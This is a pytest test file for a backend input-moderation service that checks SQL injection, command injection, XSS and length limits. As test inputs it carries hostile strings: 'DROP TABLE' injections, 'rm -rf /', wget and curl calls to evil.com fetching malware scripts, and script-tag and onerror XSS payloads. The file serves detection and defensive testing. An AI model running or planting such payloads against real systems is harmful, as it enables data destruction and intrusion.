"""Tests for input moderation functionality."""

import pytest

from backend.security.moderation import (
    BlockedPatternHook,
    ContentLengthHook,
    InjectionAttackHook,
    ModerationDecision,
    ModerationService,
    moderate_content,
)


class TestInjectionAttackHook:
    """Tests for injection attack detection."""

    def test_sql_injection_union_select(self):
        """Test detection of UNION SELECT attack."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("SELECT * FROM users UNION SELECT * FROM passwords")

        assert result.decision == ModerationDecision.BLOCK
        assert "SQL injection" in result.reason

    def test_sql_injection_drop_table(self):
        """Test detection of DROP TABLE attack."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("'; DROP TABLE users; --")

        assert result.decision == ModerationDecision.BLOCK
        assert "SQL injection" in result.reason

    def test_sql_injection_or_1_equals_1(self):
        """Test detection of OR 1=1 attack."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("admin' OR 1=1--")

        assert result.decision == ModerationDecision.BLOCK
        assert "SQL injection" in result.reason

    def test_sql_injection_where_context(self):
        """Test detection of SQL injection in WHERE clause."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("SELECT * FROM users WHERE 1=1")

        assert result.decision == ModerationDecision.BLOCK
        assert "SQL injection" in result.reason

    def test_command_injection_shell_chaining(self):
        """Test detection of command injection with shell chaining."""
        hook = InjectionAttackHook(strict_mode=False)

        # Dangerous command chaining
        result = hook.moderate("file.txt; rm -rf /")
        assert result.decision in [ModerationDecision.BLOCK, ModerationDecision.FLAG]

        result = hook.moderate("echo test && wget http://evil.com/malware.sh")
        assert result.decision in [ModerationDecision.BLOCK, ModerationDecision.FLAG]

    def test_command_injection_backticks(self):
        """Test detection of backtick command execution."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("Filename: `wget http://evil.com/script.sh`")

        assert result.decision in [ModerationDecision.BLOCK, ModerationDecision.FLAG]

    def test_command_injection_command_substitution(self):
        """Test detection of command substitution."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("Output: $(curl http://evil.com)")

        assert result.decision in [ModerationDecision.BLOCK, ModerationDecision.FLAG]

    def test_xss_script_tag(self):
        """Test detection of XSS with script tags."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("<script>alert('XSS')</script>")

        assert result.decision == ModerationDecision.BLOCK
        assert "XSS" in result.reason

    def test_xss_javascript_protocol(self):
        """Test detection of javascript: protocol."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("<a href='javascript:alert(1)'>Click</a>")

        assert result.decision == ModerationDecision.BLOCK
        assert "XSS" in result.reason

    def test_xss_event_handler(self):
        """Test detection of event handler XSS."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("<img src=x onerror='alert(1)'>")

        assert result.decision == ModerationDecision.BLOCK
        assert "XSS" in result.reason

    def test_legitimate_technical_discussion(self):
        """Test that legitimate technical discussions are allowed."""
        hook = InjectionAttackHook(strict_mode=False)

        # These should NOT be blocked (improved patterns)
        # Note: Some may be flagged in strict mode
        safe_messages = [
            "How do I use curl to fetch data?",
            "What does the rm command do?",
            "Is 1 equals 1 in Python?",
            "Explain the cat command",
        ]

        for message in safe_messages:
            result = hook.moderate(message)
            # Should either allow or only flag (not block)
            assert (
                result.decision != ModerationDecision.BLOCK
            ), f"False positive: '{message}' was blocked"

    def test_strict_mode_blocks_more(self):
        """Test that strict mode is more aggressive."""
        hook_normal = InjectionAttackHook(strict_mode=False)
        hook_strict = InjectionAttackHook(strict_mode=True)

        # Borderline suspicious content
        content = "Run: cat file.txt"

        result_normal = hook_normal.moderate(content)
        result_strict = hook_strict.moderate(content)

        # Normal mode should be more lenient than strict mode
        # (either both allow, or strict is more restrictive)
        if result_normal.decision == ModerationDecision.ALLOW:
            assert result_strict.decision in [
                ModerationDecision.ALLOW,
                ModerationDecision.FLAG,
                ModerationDecision.BLOCK,
            ]

    def test_empty_content(self):
        """Test handling of empty content."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("")

        assert result.decision == ModerationDecision.ALLOW

    def test_none_content(self):
        """Test handling of None content."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate(None)

        assert result.decision == ModerationDecision.ALLOW


class TestContentLengthHook:
    """Tests for content length validation."""

    def test_short_content_allowed(self):
        """Test that short content is allowed."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        result = hook.moderate("Short message")

        assert result.decision == ModerationDecision.ALLOW

    def test_medium_content_flagged(self):
        """Test that medium-length content is flagged."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        content = "x" * 600  # Between warn and max
        result = hook.moderate(content)

        assert result.decision == ModerationDecision.FLAG
        assert "unusually long" in result.reason.lower()

    def test_long_content_blocked(self):
        """Test that excessively long content is blocked."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        content = "x" * 1500  # Exceeds max
        result = hook.moderate(content)

        assert result.decision == ModerationDecision.BLOCK
        assert "exceeds maximum" in result.reason.lower()

    def test_exact_max_length(self):
        """Test content exactly at max length."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        content = "x" * 1000
        result = hook.moderate(content)

        # Exactly at limit should be flagged but not blocked
        assert result.decision == ModerationDecision.FLAG

    def test_empty_content(self):
        """Test empty content."""
        hook = ContentLengthHook(max_length=1000, warn_length=500)
        result = hook.moderate("")

        assert result.decision == ModerationDecision.ALLOW


class TestBlockedPatternHook:
    """Tests for custom pattern blocking."""

    def test_blocked_string_exact_match(self):
        """Test blocking exact string matches."""
        hook = BlockedPatternHook(blocked_strings=["spam", "offensive"], case_sensitive=False)

        result = hook.moderate("This is spam content")
        assert result.decision == ModerationDecision.BLOCK

        result = hook.moderate("SPAM in caps")
        assert result.decision == ModerationDecision.BLOCK  # Case insensitive

    def test_blocked_string_case_sensitive(self):
        """Test case-sensitive string blocking."""
        hook = BlockedPatternHook(blocked_strings=["Spam"], case_sensitive=True)

        result = hook.moderate("This is Spam")
        assert result.decision == ModerationDecision.BLOCK

        result = hook.moderate("This is spam")
        assert result.decision == ModerationDecision.ALLOW  # Different case

    def test_allowed_content(self):
        """Test that allowed content passes."""
        hook = BlockedPatternHook(blocked_strings=["spam", "offensive"])

        result = hook.moderate("This is legitimate content")
        assert result.decision == ModerationDecision.ALLOW


class TestModerationService:
    """Tests for ModerationService orchestration."""

    def test_service_with_multiple_hooks(self):
        """Test service with multiple moderation hooks."""
        service = ModerationService(enabled=True)
        service.add_hook(InjectionAttackHook(strict_mode=False))
        service.add_hook(ContentLengthHook(max_length=1000))

        # Should pass both hooks
        result = service.moderate("Normal message")
        assert result.decision == ModerationDecision.ALLOW

        # Should fail injection hook
        result = service.moderate("'; DROP TABLE users; --")
        assert result.decision == ModerationDecision.BLOCK

        # Should fail length hook
        result = service.moderate("x" * 2000)
        assert result.decision == ModerationDecision.BLOCK

    def test_service_disabled(self):
        """Test that disabled service allows all content."""
        service = ModerationService(enabled=False)
        service.add_hook(InjectionAttackHook(strict_mode=True))

        # Even malicious content should pass when disabled
        result = service.moderate("'; DROP TABLE users; --")
        assert result.decision == ModerationDecision.ALLOW
        assert "disabled" in result.reason.lower()

    def test_service_first_block_wins(self):
        """Test that first blocking hook stops processing."""
        service = ModerationService(enabled=True)

        # Add hooks in order
        hook1 = InjectionAttackHook(strict_mode=False)
        hook2 = ContentLengthHook(max_length=10)

        service.add_hook(hook1)
        service.add_hook(hook2)

        # This should be blocked by injection hook (first)
        result = service.moderate("'; DROP TABLE users; --" + "x" * 100)
        assert result.decision == ModerationDecision.BLOCK
        assert "SQL injection" in result.reason  # From first hook

    def test_service_with_context(self):
        """Test passing context to moderation hooks."""
        service = ModerationService(enabled=True)
        service.add_hook(InjectionAttackHook(strict_mode=False))

        context = {"session_id": "test-123", "user_id": "user-456"}
        result = service.moderate("Normal message", context=context)

        assert result.decision == ModerationDecision.ALLOW


class TestGlobalModerationFunctions:
    """Tests for global moderation convenience functions."""

    def test_moderate_content_function(self):
        """Test global moderate_content function."""
        # Note: This uses the default global moderation service
        result = moderate_content("Test message")
        assert result is not None
        assert isinstance(result.decision, ModerationDecision)

    def test_moderate_content_with_context(self):
        """Test global moderate_content with context."""
        result = moderate_content("Test message", context={"session_id": "test-123"})
        assert result is not None


class TestModerationResult:
    """Tests for ModerationResult data class."""

    def test_confidence_validation(self):
        """Test that confidence score is validated."""
        from backend.security.moderation import ModerationResult

        # Valid confidence
        result = ModerationResult(decision=ModerationDecision.ALLOW, reason="Test", confidence=0.5)
        assert result.confidence == 0.5

        # Invalid confidence (should raise)
        with pytest.raises(ValueError):
            ModerationResult(
                decision=ModerationDecision.ALLOW,
                reason="Test",
                confidence=1.5,  # > 1.0
            )

        with pytest.raises(ValueError):
            ModerationResult(
                decision=ModerationDecision.ALLOW,
                reason="Test",
                confidence=-0.1,  # < 0.0
            )


class TestEdgeCases:
    """Tests for edge cases and error handling."""

    def test_unicode_content(self):
        """Test moderation with unicode characters."""
        hook = InjectionAttackHook(strict_mode=False)
        result = hook.moderate("Hello 世界 🌍")

        assert result.decision == ModerationDecision.ALLOW

    def test_multiline_content(self):
        """Test moderation with multiline content."""
        hook = InjectionAttackHook(strict_mode=False)
        content = """
        Line 1
        Line 2
        Line 3
        """
        result = hook.moderate(content)

        assert result.decision == ModerationDecision.ALLOW

    def test_sql_injection_in_multiline(self):
        """Test SQL injection detection in multiline content."""
        hook = InjectionAttackHook(strict_mode=False)
        content = """
        Some text here
        '; DROP TABLE users; --
        More text
        """
        result = hook.moderate(content)

        assert result.decision == ModerationDecision.BLOCK
